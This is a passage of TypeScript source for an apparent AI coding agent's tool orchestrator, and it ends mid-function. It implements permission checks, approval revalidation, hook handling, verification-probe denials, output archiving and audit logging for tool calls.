import {AsyncLocalStorage} from 'node:async_hooks';
import {createHash} from 'node:crypto';
import {
  browserProbeTool,
  FutrynError,
  normalizeVerificationQaPath,
  permissionRuleDecision,
  readOptimizationFlags,
  readVisibilityFor,
  toolResultSchema,
  uiProbeTool,
  verificationProbeSchema,
  type UiProbePlatform,
  type CommandOutputChunk,
  type HookRanEvent,
  type PermissionDecision,
  type SubagentEvent,
  type ToolCall,
  type ToolResult,
  type VerificationDispatch,
  type VerificationProbe,
  type VerificationWorkspaceObservation,
} from '@cosmew/contracts';
import {
  classifyCommand,
  commandText,
  evaluateRead,
  evaluateExec,
  evaluateStdin,
  evaluateWrite,
  isKnownSafeCommand,
  isProgramLaunch,
  isSensitiveConfigKey,
  matchesExcludedCommand,
  PROTECTED_STATE_READ_REASON,
} from '@cosmew/security';
import {ensureShellParser, shellParsers} from './exec/shell-parse';
import {reviewKnownSafePaths} from './exec/known-safe';
import {toCodePointColumn, type LspDiagnostic} from '@cosmew/code-intel';
import {WriteBoundaryError, WorkspaceDenied, type ResolvedPath} from '@cosmew/workspace';
import {
  commandGrantTarget,
  effectiveSandboxMode,
  sandboxConfig,
  type ApprovalDecision,
  type ApprovalRequest,
  type Audit,
  type ToolDispatcherOptions,
  type ToolOutput,
} from './context';
import {probeDigest, probeText, verificationCwd} from './handlers/verification-probes';
import {testSummary} from './exec/test-summary';
import {NativeCommandRuntime} from './exec/native';
import {BrowserObservations, browserServerLogs} from './exec/verification-browser';
import {UiObservations} from './exec/verification-ui-adapter';
import {inspectScreenshotAttachment} from './exec/visual-inspect';
import type {ToolHandler} from './handlers/types';
import {verificationPlanHandler} from './handlers/verification-plan';
import {verificationQaHandler} from './handlers/verification-qa';
import type {PreparedTool} from './handlers/types';
import {ownedStdinSession} from './handlers/stdin';
import {join} from 'node:path';
import {VerificationWorkspace} from './verification-workspace';
import {
  additionalDirectories,
  resolveWorkspacePath,
  readTargetDecision,
  outsideWorkingDirectories,
  OUTSIDE_WORKING_DIRECTORIES_MESSAGE,
} from './working-roots';
import {clipBytes} from './limits';
import {plainTerminalText} from './exec/output';
import {detectRuntimeErrors} from './exec/runtime-errors';
import {ToolRouter} from './router';
import {outputPermissionContext} from './output-archive';
import {PatchFormatter} from './runtimes/format-patch';
import {lessonPaths, lessonToolTarget} from './lesson-evidence';

type Authorization = {
  gate: ToolOutput | null;
  viaSession: boolean;
  scopeHash?: string;
  sourceRead?: {file: ResolvedPath; decision: PermissionDecision};
  readDecision?: PermissionDecision;
  policyDenied?: string;
  denialReason?: string;
};
type ProbeBlock = {probe: VerificationProbe; code: string; detail?: string};
type PreparedCommand = Extract<PreparedTool, {kind: 'command'}>;
type CommandPathReview = ReturnType<typeof reviewKnownSafePaths>;

const ARCHIVE_TAIL_LIMIT = 8192;
const ARCHIVE_SESSION_LIMIT = 128;
const APPROVED_PROGRAM_SESSION_LIMIT = 128;
const FORMAT_TOOLS = new Set(['edit', 'multiedit', 'write', 'apply_patch']);
export const isLspTool = (name: string): boolean => name === 'lsp' || name === 'lsp_rename';
type ArchiveTail = {text: string; skipLine: boolean};
type ArchiveTails = Record<'stdout' | 'stderr', ArchiveTail>;

interface ActiveHookTurnContext {
  toolName: string;
  toolUseId: string;
  getHookInput: () => unknown;
  enabled: boolean;
  onEvent?: (event: SubagentEvent | HookRanEvent) => void;
  addPermissionContext: (text: string) => void;
}

/** Shared invocation lifecycle. Discovery never replaces policy, approval or launch-time checks. */
export class ToolOrchestrator {
  private readonly outputFolding = readOptimizationFlags().outputFolding;
  // Only in-flight duplicates are fenced. Completed calls are not cached/replayed across grants.
  private readonly active = new Set<string>();
  private readonly activeHookContext = new AsyncLocalStorage<ActiveHookTurnContext>();
  private readonly archiveTails = new Map<string, ArchiveTails>();
  private readonly approvedProgramSessions = new Map<string, string>();
  private readonly patchFormatter: PatchFormatter;
  private readonly workspace: VerificationWorkspace;
  private readonly browser: BrowserObservations;
  private readonly ui: UiObservations;
  private readonly blockedProbes = new WeakMap<VerificationDispatch, Map<string, ProbeBlock>>();
  constructor(
    private readonly options: ToolDispatcherOptions,
    private readonly router: ToolRouter,
    private readonly probes: ReadonlyMap<string, ToolHandler>,
    private readonly browserTools: () => string[],
    private readonly uiTools: (platform: UiProbePlatform) => string[],
    readOracle: NonNullable<import('@cosmew/contracts').ToolPort['verificationOracle']>,
  ) {
    this.workspace = new VerificationWorkspace(options, readOracle);
    this.ui = UiObservations.forConnection(options.mcp);
    this.browser = BrowserObservations.forConnection(options.mcp, {
      inspectScreenshot: inspectScreenshotAttachment,
      serverLogs: (observation, url, sessionId) => browserServerLogs(options, observation, url, sessionId),
    });
    this.patchFormatter = new PatchFormatter(options, (decision, request, audit, signal) =>
      this.permission(
        decision,
        request,
        request.scopeKey,
        request.target,
        audit,
        'Formatter denied by policy.',
        'Formatter permission declined.',
        signal,
      ),
    );
  }

  async verificationWorkspace(dispatch: VerificationDispatch): Promise<void> {
    await this.workspace.observe(dispatch);
  }

  async invoke(
    call: ToolCall,
    signal?: AbortSignal,
    onOutput?: (chunk: CommandOutputChunk) => void,
    onEvent?: (event: SubagentEvent | HookRanEvent) => void,
    userSkill = false,
    checkpointRestore?: 'rewind' | 'one-step',
    verification?: VerificationDispatch,
  ): Promise<ToolResult> {
    signal?.throwIfAborted();
    const audit: Audit = record =>
      this.options.audit?.({
        at: new Date().toISOString(),
        callId: call.id,
        tool: call.name,
        ...record,
        target: record.target === null ? null : this.options.redact(record.target),
      });
    let authorizationScopeHash: string | undefined;
    let archiveSource: import('@cosmew/contracts').OutputArchiveSource | undefined;
    let archiveContext: string | undefined;
    let archiveScope: import('@cosmew/contracts').OutputArchiveScope | undefined;
    let capturedEvidence: {content: string; truncated: boolean} | undefined;
    let learnedTarget: ToolResult['lessonEvidence'];
    let changedPaths: string[] | undefined;
    let appliedPaths: string[] = [];
    let endObservation: (() => void) | undefined;
    let unscopedChange: true | undefined;
    const observation: ToolResult['verification'] = verification ? {} : undefined;
    let shellWorkspace: VerificationWorkspaceObservation | undefined;
    const learn = this.options.lessonsEnabled?.() === true;
    const finish = (
      {
        archiveReadProjection,
        commandCapture,
        commandObservation: _commandObservation,
        mcpReport: _mcpReport,
        verificationProbe,
        readPaths: _readPaths,
        readCursor,
        lessonPaths: earlyPaths,
        lessonEvidence: _producerEvidence,
        verification: _producerVerification,
        ...result
      }: ToolOutput,
      hookContext?: string,
    ): ToolResult => {
      if (observation && verificationProbe && this.probes.has(call.name)) {
        observation.probe = verificationProbeSchema.parse(verificationProbe);
      }
      // Native Read is the only producer of this private receipt. Its page was redacted
      // before slicing, including matches that cross this page's boundaries.
      const cursorPage = call.name === 'read' ? readCursor : undefined;
      if (cursorPage) signal?.throwIfAborted();
      if (cursorPage && !cursorPage.publish())
        return finish({
          status: 'error',
          code: 'READ_CURSOR_UNAVAILABLE',
          target: result.target,
          content: 'Read cursor unavailable. Start a fresh read at the desired line or column.',
        });
      let content = cursorPage ? result.content : this.options.redact(result.content);
      const cursorFooter = cursorPage?.next
        ? '\n\n[continue line ' + cursorPage.line + ' with read cursor ' + cursorPage.next + ']'
        : '';
      if (hookContext) content += this.options.redact('\n\n[Hook context]\n' + hookContext);
      let pointer = '';
      let evidenceOutputId: string | undefined;
      const attachments = result.attachments?.map(a => ({
        ...a,
        ...(a.name ? {name: this.options.redact(a.name)} : {}),
      }));
      const archived = capturedEvidence?.content ?? content;
      const sourceTruncated = capturedEvidence?.truncated ?? !!result.truncated;
      // Hash the actual evidence so two shell previews with different middle output
      // do not share a digest. Producer-supplied handles are never authoritative.
      const evidenceDigest = createHash('sha256')
        .update(
          JSON.stringify([
            content,
            attachments ?? null,
            !!result.truncated,
            ...(commandCapture ? [archived, sourceTruncated] : []),
          ]),
        )
        .digest('hex');
      // Best-effort evidence persistence must never turn a completed side effect into a retryable failure.
      const budget = call.name === 'skill' ? 65536 : 60000;
      const contentBytes = Buffer.byteLength(content);
      const skipCompleteReadArchive = this.outputFolding && archiveSource?.tool === 'read';
      const publishArchivePointer =
        commandCapture ||
        result.truncated ||
        contentBytes > budget ||
        (!skipCompleteReadArchive && contentBytes > 24000);
      const archiveProjection = archiveReadProjection && result.status === 'ok';
      const checkResult =
        (call.name === 'exec_command' || call.name === 'write_stdin') && result.exitCode !== undefined;
      if (
        archiveSource &&
        !cursorPage &&
        archiveScope?.session &&
        archiveContext &&
        result.status !== 'denied' &&
        (publishArchivePointer || archiveProjection || checkResult)
      ) {
        try {
          const outputId = this.options.outputArchive!.store.put(archiveScope, {
            content: archived,
            source: {...archiveSource, truncated: sourceTruncated},
            permissionContext: archiveContext,
            sourceTruncated,
          });
          evidenceOutputId = outputId;
          if (publishArchivePointer || archiveProjection)
            pointer = `\n\n[tool_output output_id=${outputId}; use tool_output to retrieve archived evidence]`;
        } catch {
          if (publishArchivePointer)
            pointer = '\n\n[tool_output unavailable: archive storage failed; captured evidence cannot be retrieved.]';
        }
      }
      const clipped = clipBytes(content, budget - Buffer.byteLength(pointer + cursorFooter));
      content = clipped.text + pointer + cursorFooter;
      const final = toolResultSchema.parse({
        ...result,
        ...(learn && (learnedTarget || earlyPaths || changedPaths)
          ? {
              lessonEvidence: {
                ...learnedTarget,
                ...(earlyPaths ? {paths: lessonPaths(earlyPaths, this.options.redact)} : {}),
                ...(changedPaths ? {changedPaths} : {}),
                ...(unscopedChange ? {unscopedChange} : {}),
              },
            }
          : {}),
        ...(observation && Object.keys(observation).length ? {verification: observation} : {}),
        evidenceDigest,
        evidenceOutputId,
        ...(result.skillDirectory ? {skillDirectory: this.options.redact(result.skillDirectory)} : {}),
        ...(result.target ? {target: this.options.redact(result.target)} : {}),
        ...(result.attachments ? {attachments} : {}),
        content,
        truncated: result.truncated || clipped.clipped || undefined,
        callId: call.id,
        name: call.name,
        ...(authorizationScopeHash ? {authorizationScopeHash} : {}),
      });
      audit({target: final.target ?? null, phase: 'completed', outcome: final.status, code: final.code});
      return final;
    };
    const finishProbeBlock = ({probe, code, detail}: ProbeBlock): ToolResult => {
      if (observation) observation.probe = probe;
      audit({target: call.name, phase: 'decided', decision: 'deny', reason: 'verification-authorization'});
      return finish({
        status: 'denied',
        code,
        content: `${detail ? detail + ' ' : ''}This check was declined (${probe.authorizationDenied}). Do not retry or work around it. Report it as not verified.`,
      });
    };
    let effectiveInput: unknown = call.input;
    const probeKey = (prepared: PreparedTool | ToolOutput) => {
      if (!verification) return;
      if (!('kind' in prepared)) {
        const probe = prepared.verificationProbe;
        if (probe?.kind === 'http') return JSON.stringify(['http', probe.target.url, probe.target.method]);
        return;
      }
      if (prepared.kind === 'verification-http')
        return JSON.stringify(['http', prepared.target.url, prepared.target.method]);
      if (prepared.kind === 'command' && call.name === 'verify_terminal')
        return JSON.stringify(['terminal', prepared.file.absolute, prepared.command]);
      if (prepared.kind === 'mcp') {
        const session = this.options.sessionId?.();
        const uiTool = uiProbeTool(call.name);
        if (uiTool && this.uiTools(uiTool.platform).includes(call.name)) {
          const context = this.ui.approvalContext(
            call.name,
            prepared.uiInput,
            prepared.identity,
            session,
            this.options.redact,
          );
          return JSON.stringify([call.name, prepared.identity, session, context?.target]);
        }
        return this.browser.targetKey(call.name, effectiveInput, prepared.identity, session);
      }
    };
    let uiDenialReceipt: ReturnType<UiObservations['denialReceipt']>;
    let uiDenialKey: string | undefined;
    const blockProbe = (
      prepared: PreparedTool,
      reason: string,
      rule?: string,
      code = 'DENIED',
      detail?: string,
    ): ToolResult | undefined => {
      const key = uiDenialKey ?? probeKey(prepared);
      if (!verification || key === undefined) return;
      const policyDenied = rule && probeText(this.options.redact, rule, 256).replace(/\s+/g, ' ').trim();
      const denial = {
        authorizationDenied: policyDenied ? `denied by rule ${policyDenied}` : reason,
        ...(policyDenied ? {policyDenied} : {}),
      };
      let probe: VerificationProbe | undefined;
      const kind = prepared.kind;
      if (kind === 'verification-http') {
        probe = {
          kind: 'http',
          target: prepared.target,
          observation: {},
          assertions: [],
          excerpt: '',
          digest: probeDigest([prepared.target, denial]),
          ...denial,
        };
      } else if (kind === 'command') {
        const target = {
          command: probeText(this.options.redact, prepared.command, 32768),
          cwd: probeText(this.options.redact, verificationCwd(prepared.file.relative)),
          keys: probeText(this.options.redact, prepared.probeKeys?.join('') ?? '', 4096),
        };
        probe = {
          kind: 'terminal',
          target,
          observation: {screen: '', rows: 0, cols: 0, cursorRow: 0},
          assertions: [],
          excerpt: '',
          digest: probeDigest([target, denial]),
          ...denial,
        };
      } else if (kind === 'mcp') {
        const session = this.options.sessionId?.();
        probe =
          this.browser.denied(call.name, effectiveInput, prepared.identity, session, this.options.redact, denial) ??
          uiDenialReceipt?.(denial);
      }
      if (!probe) return;
      const blocked = this.blockedProbes.get(verification) ?? new Map();
      if (!this.blockedProbes.has(verification)) this.blockedProbes.set(verification, blocked);
      const block = {probe, code, detail};
      blocked.set(key, block);
      return finishProbeBlock(block);
    };
    const finishAuthorization = (prepared: PreparedTool, output: ToolOutput, authorization?: Authorization) =>
      (verification &&
        output.status === 'denied' &&
        blockProbe(
          prepared,
          authorization?.denialReason ??
            (output.code === 'MODE_RESTRICTED'
              ? 'denied by the current permission mode'
              : 'approval was revoked or permissions changed'),
          authorization?.policyDenied ?? this.probeDenyRule(call.name, prepared),
          output.code,
        )) ||
      finish(output);
    audit({target: null, phase: 'requested'});
    if (this.active.has(call.id))
      return finish({
        status: 'error',
        code: 'DUPLICATE_CALL',
        content: 'A tool call with this ID is already in progress.',
      });
    if (call.name === 'restore_checkpoint' && !checkpointRestore)
      return finish({status: 'denied', code: 'DENIED', content: 'Checkpoint restore is a host operation.'});
    let hookInputForHooks: unknown = effectiveInput;
    let preHookContext: string | undefined;
    const permHookContexts: string[] = [];
    const hooksActive = Boolean(this.options.hooks && !userSkill && checkpointRestore !== 'one-step');
    const hookTurnContext: ActiveHookTurnContext = {
      toolName: call.name,
      toolUseId: call.id,
      getHookInput: () => hookInputForHooks,
      enabled: hooksActive,
      onEvent,
      addPermissionContext: text => {
        if (text) permHookContexts.push(text);
      },
    };
    const finishFailure = async (errorOutput: ToolOutput): Promise<ToolResult> => {
      let failureHookContext: string | undefined;
      if (hooksActive && this.options.hooks && errorOutput.status === 'error') {
        try {
          const failOutcome = await this.options.hooks.run(
            {
              event: 'PostToolUseFailure',
              sessionId: this.options.sessionId?.(),
              turnId: this.options.turnId?.(),
              cwd: this.options.workspace.root,
              permissionMode: sandboxConfig(this.options).permissionMode,
              toolName: call.name,
              toolUseId: call.id,
              toolInput: hookInputForHooks,
              toolResult: {
                status: errorOutput.status,
                ...(errorOutput.code ? {code: errorOutput.code} : {}),
                content: errorOutput.content,
              },
              ...(errorOutput.code ? {errorCode: errorOutput.code} : {}),
              errorMessage: errorOutput.content,
            },
            signal,
          );
          for (const ev of failOutcome.events) onEvent?.(ev);
          failureHookContext = failOutcome.additionalContext;
        } catch (hookError) {
          if (signal?.aborted || (hookError instanceof FutrynError && hookError.code === 'CANCELLED')) {
            throw new FutrynError('CANCELLED');
          }
        }
      }
      const extra = [preHookContext, ...permHookContexts, failureHookContext].filter(Boolean).join('\n\n');
      return finish(errorOutput, extra || undefined);
    };
    this.active.add(call.id);
    return await this.activeHookContext.run(hookTurnContext, async () => {
      try {
        const verificationHandler = verification
          ? call.name === 'verification_plan'
            ? verificationPlanHandler(verification)
            : call.name === 'verify_qa' && typeof verification.runQa === 'function'
              ? verificationQaHandler(verification)
              : this.probes.get(call.name)
          : undefined;
        const resolve = () => {
          if (!verificationHandler) return this.router.resolve(call.name);
          if (this.probes.has(call.name) && !verificationHandler.available())
            return (
              verificationHandler.unavailable ?? {
                status: 'error' as const,
                code: 'TOOL_UNAVAILABLE',
                content: 'This verification capability is unavailable.',
              }
            );
          return {handler: verificationHandler};
        };
        const resolved = resolve();
        if (!('handler' in resolved)) return finish(resolved);
        type PrepareResult =
          | {early: ToolResult}
          | {
              prepared: Exclude<PreparedTool, {kind: 'deferred'}>;
              lspRule: Awaited<ReturnType<ToolOrchestrator['authorizeLspRule']>> | undefined;
            };
        const finishPrepareAfterLsp = (
          initialPrepared: PreparedTool | ToolOutput,
          nextLspRule: Awaited<ReturnType<ToolOrchestrator['authorizeLspRule']>> | undefined,
        ): PrepareResult | Promise<PrepareResult> => {
          if (nextLspRule?.gate) return {early: finish(nextLspRule.gate)};
          const key = probeKey(initialPrepared);
          uiDenialKey = undefined;
          uiDenialReceipt = undefined;
          if (
            key !== undefined &&
            'kind' in initialPrepared &&
            initialPrepared.kind === 'mcp' &&
            uiProbeTool(call.name)
          ) {
            uiDenialKey = key;
            uiDenialReceipt = this.ui.denialReceipt(
              call.name,
              initialPrepared.uiInput,
              initialPrepared.identity,
              this.options.sessionId?.(),
              this.options.redact,
            );
          }
          const blocked =
            verification && key !== undefined ? this.blockedProbes.get(verification)?.get(key) : undefined;
          if (blocked) return {early: finishProbeBlock(blocked)};
          if (verification && 'kind' in initialPrepared) {
            const rule = this.probeDenyRule(call.name, initialPrepared);
            const denied = rule && blockProbe(initialPrepared, 'denied by current policy', rule);
            if (denied) return {early: denied};
          }
          if (this.probes.has(call.name) && this.verificationRestriction(call.name)) {
            audit({target: call.name, phase: 'decided', decision: 'deny', reason: 'verification-policy'});
            const denied = {
              status: 'denied',
              code: 'DENIED',
              content: 'This runtime probe is restricted by current permissions.',
            } as const;
            return {
              early:
                'kind' in initialPrepared
                  ? (blockProbe(initialPrepared, 'denied by the current permission mode') ?? finish(denied))
                  : finish(denied),
            };
          }
          const finalizePrepared = (nextPrepared: PreparedTool | ToolOutput): PrepareResult => {
            signal?.throwIfAborted();
            const changedLspRule = nextLspRule?.revalidate();
            if (changedLspRule) return {early: finish(changedLspRule)};
            if (!('kind' in nextPrepared) || nextPrepared.kind === 'deferred') {
              if (!('kind' in nextPrepared) && nextPrepared.status === 'denied')
                audit({target: null, phase: 'decided', decision: 'deny', reason: 'write-boundary'});
              if ('kind' in nextPrepared)
                return {early: finish({status: 'error', code: 'INVALID_STATE', content: 'The tool did not resolve.'})};
              return {early: finish(nextPrepared)};
            }
            return {prepared: nextPrepared, lspRule: nextLspRule};
          };
          // A tool that must ask a helper (language server) before it knows its effect resolves first;
          // what it resolves to then goes through the same validation, policy and approval (ADR 0043).
          if ('kind' in initialPrepared && initialPrepared.kind === 'deferred') {
            return (async (): Promise<PrepareResult> => {
              const read = await this.authorizeRead(call.name, initialPrepared.file, audit, signal);
              if (read.gate) return {early: finish(read.gate)};
              signal?.throwIfAborted();
              const denied = this.revalidateRead(
                initialPrepared.file,
                read.viaSession,
                audit,
                true,
                undefined,
                read.readDecision,
              );
              if (denied) return {early: finish(denied)};
              const lspDenied = nextLspRule?.revalidate();
              if (lspDenied) return {early: finish(lspDenied)};
              const current = resolve();
              if (!('handler' in current) || current.handler !== resolved.handler)
                return {
                  early: finish({
                    status: 'denied',
                    code: 'DENIED',
                    content: 'The tool registration changed before execution.',
                  }),
                };
              const resolvedPrepared = await initialPrepared.resolve(signal);
              return finalizePrepared(resolvedPrepared);
            })();
          }
          return finalizePrepared(initialPrepared);
        };
        const prepareEffective = (rawInput: unknown): PrepareResult | Promise<PrepareResult> => {
          const nextPrepared = resolved.handler.prepare(rawInput, userSkill);
          if (
            isLspTool(call.name) &&
            'kind' in nextPrepared &&
            (nextPrepared.kind === 'read' || nextPrepared.kind === 'deferred')
          ) {
            return this.authorizeLspRule(call.name, nextPrepared.file, audit, signal).then(nextLspRule =>
              finishPrepareAfterLsp(nextPrepared, nextLspRule),
            );
          }
          return finishPrepareAfterLsp(nextPrepared, undefined);
        };
        const initialPrepareOrPromise = prepareEffective(effectiveInput);
        const initialPrepare =
          initialPrepareOrPromise instanceof Promise ? await initialPrepareOrPromise : initialPrepareOrPromise;
        if ('early' in initialPrepare) return initialPrepare.early;
        let {prepared, lspRule} = initialPrepare;
        // Test auth values are scoped to the attested socket and must never reach hooks.
        let hookInput =
          prepared.kind === 'verification-http' && effectiveInput && typeof effectiveInput === 'object'
            ? Object.fromEntries(Object.entries(effectiveInput).filter(([key]) => key !== 'test_auth'))
            : effectiveInput;
        hookInputForHooks = hookInput;
        if (learn) learnedTarget = lessonToolTarget(call.name, prepared, this.options.redact);
        if (this.options.hooks && !userSkill && checkpointRestore !== 'one-step') {
          const preOutcome = await this.options.hooks.run(
            {
              event: 'PreToolUse',
              sessionId: this.options.sessionId?.(),
              turnId: this.options.turnId?.(),
              cwd: this.options.workspace.root,
              permissionMode: sandboxConfig(this.options).permissionMode,
              toolName: call.name,
              toolUseId: call.id,
              toolInput: hookInput,
            },
            signal,
          );
          for (const ev of preOutcome.events) onEvent?.(ev);
          if (preOutcome.action === 'block') {
            audit({target: null, phase: 'decided', decision: 'deny', reason: 'hook-blocked'});
            return finishAuthorization(
              prepared,
              {
                status: 'denied',
                code: 'HOOK_BLOCKED',
                content: preOutcome.reason || `Tool ${call.name} was blocked by a PreToolUse hook.`,
              },
              {gate: null, viaSession: false, denialReason: 'blocked by a PreToolUse hook'},
            );
          }
          preHookContext = preOutcome.additionalContext;
          if (preOutcome.updatedInput) {
            // Hooks must never inject test_auth or bypass handler validation/policy/approval.
            const sanitizedUpdated = Object.fromEntries(
              Object.entries(preOutcome.updatedInput).filter(([k]) => k !== 'test_auth'),
            );
            effectiveInput = sanitizedUpdated;
            hookInput = sanitizedUpdated;
            hookInputForHooks = sanitizedUpdated;
            const updatedPrepare = await prepareEffective(effectiveInput);
            if ('early' in updatedPrepare) return updatedPrepare.early;
            prepared = updatedPrepare.prepared;
            lspRule = updatedPrepare.lspRule;
            if (learn) learnedTarget = lessonToolTarget(call.name, prepared, this.options.redact);
          }
        }
        if (prepared.kind === 'web-fetch') {
          prepared.authorize = async (url, fetchSignal) => {
            const gate = await this.authorizeWeb(call.name, url, false, audit, fetchSignal);
            if (gate.gate) return false;
            fetchSignal?.throwIfAborted();
            const route = this.router.resolve(call.name);
            return 'handler' in route && route.handler === resolved.handler;
          };
        }
        if (prepared.kind === 'patch' && FORMAT_TOOLS.has(call.name) && this.patchFormatter.enabled())
          await this.patchFormatter.format(prepared, audit, signal);
        const restorePolicy =
          checkpointRestore && prepared.kind === 'patch' ? this.checkpointWritePolicy(prepared.plan) : undefined;
        const uiTool = prepared.kind === 'mcp' ? uiProbeTool(call.name) : undefined;
        const uiSession = uiTool ? this.options.sessionId?.() : undefined;
        const uiTracked = uiTool && this.uiTools(uiTool.platform).includes(call.name);
        const uiReview =
          uiTool && prepared.kind === 'mcp'
            ? this.ui.approvalContext(
                call.name,
                prepared.uiInput,
                prepared.identity,
                uiTracked ? uiSession : undefined,
                this.options.redact,
              )
            : undefined;
        const authorization =
          prepared.kind === 'verification-http'
            ? await this.authorizeVerificationHttp(prepared, audit, signal)
            : prepared.kind === 'output'
              ? await this.authorizeOutput(prepared, audit, signal)
              : prepared.kind === 'patch'
                ? await this.authorizePatch(call.name, prepared, audit, signal)
                : prepared.kind === 'command'
                  ? await this.authorizeCommand(prepared, audit, signal)
                  : prepared.kind === 'read'
                    ? await this.authorizeRead(call.name, prepared.file, audit, signal, true, !!prepared.revalidate)
                    : prepared.kind === 'web-search'
                      ? await this.authorizeWeb(call.name, prepared.target, true, audit, signal, prepared.query)
                      : prepared.kind === 'web-fetch'
                        ? {gate: null, viaSession: false}
                        : prepared.kind === 'state-write'
                          ? await this.authorizeStateWrite(call.name, prepared.target, audit, signal)
                          : prepared.kind === 'settings-read'
                            ? await this.authorizeSettingsView(call.name, prepared.section, audit, signal)
                            : prepared.kind === 'verification-plan'
                              ? await this.authorizeVerificationPlan(audit, signal)
                              : prepared.kind === 'verification-qa'
                                ? await this.authorizeVerificationQa(audit, signal)
                                : prepared.kind === 'state' || prepared.kind === 'question'
                                  ? this.authorizeState(audit, prepared.kind)
                                  : prepared.kind === 'agent'
                                    ? await this.authorizeAgent(call, prepared, audit, signal)
                                    : prepared.kind === 'mcp'
                                      ? await this.authorizeMcp(
                                          call.name,
                                          prepared.target,
                                          audit,
                                          signal,
                                          prepared.identity,
                                          prepared.reviewArguments,
                                          uiReview?.target,
                                        )
                                      : await this.authorizeSearch(call.name, prepared, audit, signal);
        authorizationScopeHash = authorization.scopeHash;
        if (authorization.gate) return finishAuthorization(prepared, authorization.gate, authorization);
        signal?.throwIfAborted();
        if (verification) {
          const rule = this.probeDenyRule(call.name, prepared);
          const denied = rule && blockProbe(prepared, 'denied by current policy', rule);
          if (denied) return denied;
        }
        // Availability/exposure may change while an approval is pending. Never execute an old route.
        const current = resolve();
        if (!('handler' in current)) return finishAuthorization(prepared, current);
        if (current.handler !== resolved.handler)
          return finishAuthorization(prepared, {
            status: 'denied',
            code: 'DENIED',
            content: 'The tool registration changed before execution.',
          });
        const revalidation =
          prepared.kind === 'read'
            ? this.revalidateRead(
                prepared.file,
                authorization.viaSession,
                audit,
                true,
                prepared.revalidate,
                prepared.readDecision ?? authorization.readDecision,
              )
            : prepared.kind === 'search'
              ? this.revalidateRead(
                  prepared.file,
                  authorization.viaSession,
                  audit,
                  true,
                  undefined,
                  authorization.readDecision,
                )
              : prepared.kind === 'command'
                ? this.revalidateCommand(prepared, authorization.viaSession, audit)
                : prepared.kind === 'output' && authorization.sourceRead
                  ? this.revalidateOutputSource(prepared, authorization, audit)
                  : prepared.kind === 'mcp'
                    ? this.revalidateMcp(call.name, prepared, authorization.viaSession, audit)
                    : null;
        if (revalidation) return finishAuthorization(prepared, revalidation);
        if (uiReview?.valid && (uiSession !== this.options.sessionId?.() || !uiReview.valid())) {
          audit({target: call.name, phase: 'decided', decision: 'deny', reason: 'revalidation'});
          return finishAuthorization(prepared, {
            status: 'denied',
            code: 'DENIED',
            content: 'The selected UI target changed before execution. Focus the intended target and retry.',
          });
        }
        if (this.probes.has(call.name) && this.verificationRestriction(call.name))
          return finishAuthorization(prepared, {
            status: 'denied',
            code: 'DENIED',
            content: 'Verification permissions changed before observation.',
          });
        const revoked = 'approval was revoked or permissions changed';
        let liveDenial: {rule?: string} | undefined;
        let authorizeNetwork: (() => boolean) | undefined;
        if (prepared.kind === 'verification-http') {
          const origin = new URL(prepared.url).origin;
          const grant = prepared.grantKey;
          const generation = this.options.grants.generationFor('network.connect');
          authorizeNetwork = () => {
            const rule = this.probeDenyRule(call.name, prepared);
            const decision = this.verificationNetworkDecision(origin);
            const allowed =
              !liveDenial &&
              !rule &&
              !this.verificationRestriction(call.name) &&
              decision.effect !== 'deny' &&
              this.options.grants.generationFor('network.connect') === generation &&
              (authorization.readDecision?.effect !== 'allow' || decision.effect === 'allow') &&
              (!authorization.viaSession || this.options.grants.has('network.connect', grant));
            if (!allowed) liveDenial ??= {rule};
            return allowed;
          };
          if (!authorizeNetwork()) {
            return blockProbe(prepared, revoked, liveDenial?.rule)!;
          }
        }
        const probeCommand =
          prepared.kind === 'command' && prepared.toolName === 'verify_terminal' ? prepared : undefined;
        const inputGeneration = this.options.grants.generationFor('process.execute');
        if (probeCommand?.probeKeys?.length) {
          const keys = await this.authorizeVerificationKeys(probeCommand, audit, signal);
          if (keys.gate) return finishAuthorization(probeCommand, keys.gate, keys);
          const rule = this.probeDenyRule(call.name, probeCommand);
          if (rule) return blockProbe(probeCommand, revoked, rule)!;
          if (
            inputGeneration !== this.options.grants.generationFor('process.execute') ||
            this.verificationRestriction(call.name)
          ) {
            return blockProbe(probeCommand, revoked)!;
          }
          const launchChanged = this.revalidateCommand(probeCommand, authorization.viaSession, audit);
          if (launchChanged) return finishAuthorization(probeCommand, launchChanged);
        }
        if (prepared.kind === 'verification-plan') {
          const policy = this.options.toolPolicy?.(call.name);
          if (
            policy === 'deny' ||
            (policy === 'ask' && authorization.readDecision?.effect !== 'ask') ||
            (authorization.viaSession && !this.options.grants.has('agent.state.write', call.name))
          ) {
            audit({target: call.name, phase: 'decided', decision: 'deny', reason: 'revalidation'});
            return finish({status: 'denied', code: 'DENIED', content: 'Verification proposal permission changed.'});
          }
        }
        if (prepared.kind === 'verification-qa') {
          const policy = this.options.toolPolicy?.(call.name);
          if (
            this.verificationQaRestricted() ||
            policy === 'deny' ||
            (policy === 'ask' && authorization.readDecision?.effect !== 'ask') ||
            (authorization.viaSession && !this.options.grants.has('agent.spawn', call.name))
          ) {
            audit({target: call.name, phase: 'decided', decision: 'deny', reason: 'revalidation'});
            return finish({status: 'denied', code: 'DENIED', content: 'Proactive QA verification permission changed.'});
          }
        }
        if (observation && prepared.kind === 'command') {
          if (call.name === 'exec_command') {
            const input = effectiveInput as {
              shell?: unknown;
              login?: boolean;
              tty?: boolean;
              dangerouslyDisableSandbox?: boolean;
            };
            if (
              prepared.file.absolute === this.options.workspace.root &&
              !prepared.outsideCwd &&
              input.shell === undefined &&
              !input.login &&
              !input.tty &&
              !input.dangerouslyDisableSandbox &&
              (process.platform !== 'win32' ||
                !prepared.command.includes('\\') ||
                (prepared.runtime instanceof NativeCommandRuntime &&
                  prepared.runtime.preservesVerificationPathSeparators(prepared.shell)))
            )
              observation.rootCommand = true;
          } else if (
            call.name === 'write_stdin' &&
            prepared.stdin &&
            !prepared.stdin.chars &&
            !prepared.stdin.interrupt
          ) {
            observation.readOnlyPoll = true;
          }
        }
        if (prepared.kind === 'settings-read') {
          const current = this.options.toolPolicy?.(call.name);
          if (
            current === 'deny' ||
            (current === 'ask' && authorization.readDecision?.effect !== 'ask') ||
            (authorization.viaSession && !this.options.grants.has('settings.read', prepared.section))
          ) {
            audit({target: prepared.section, phase: 'decided', decision: 'deny', reason: 'revalidation'});
            return finish({
              status: 'denied',
              code: 'DENIED',
              content: 'Settings view access changed before execution.',
            });
          }
        }
        if (prepared.kind === 'output' && !prepared.valid())
          return finish({
            status: 'denied',
            code: 'DENIED',
            content: 'Output permission context changed before retrieval.',
          });
        if (call.name === 'agent_message') {
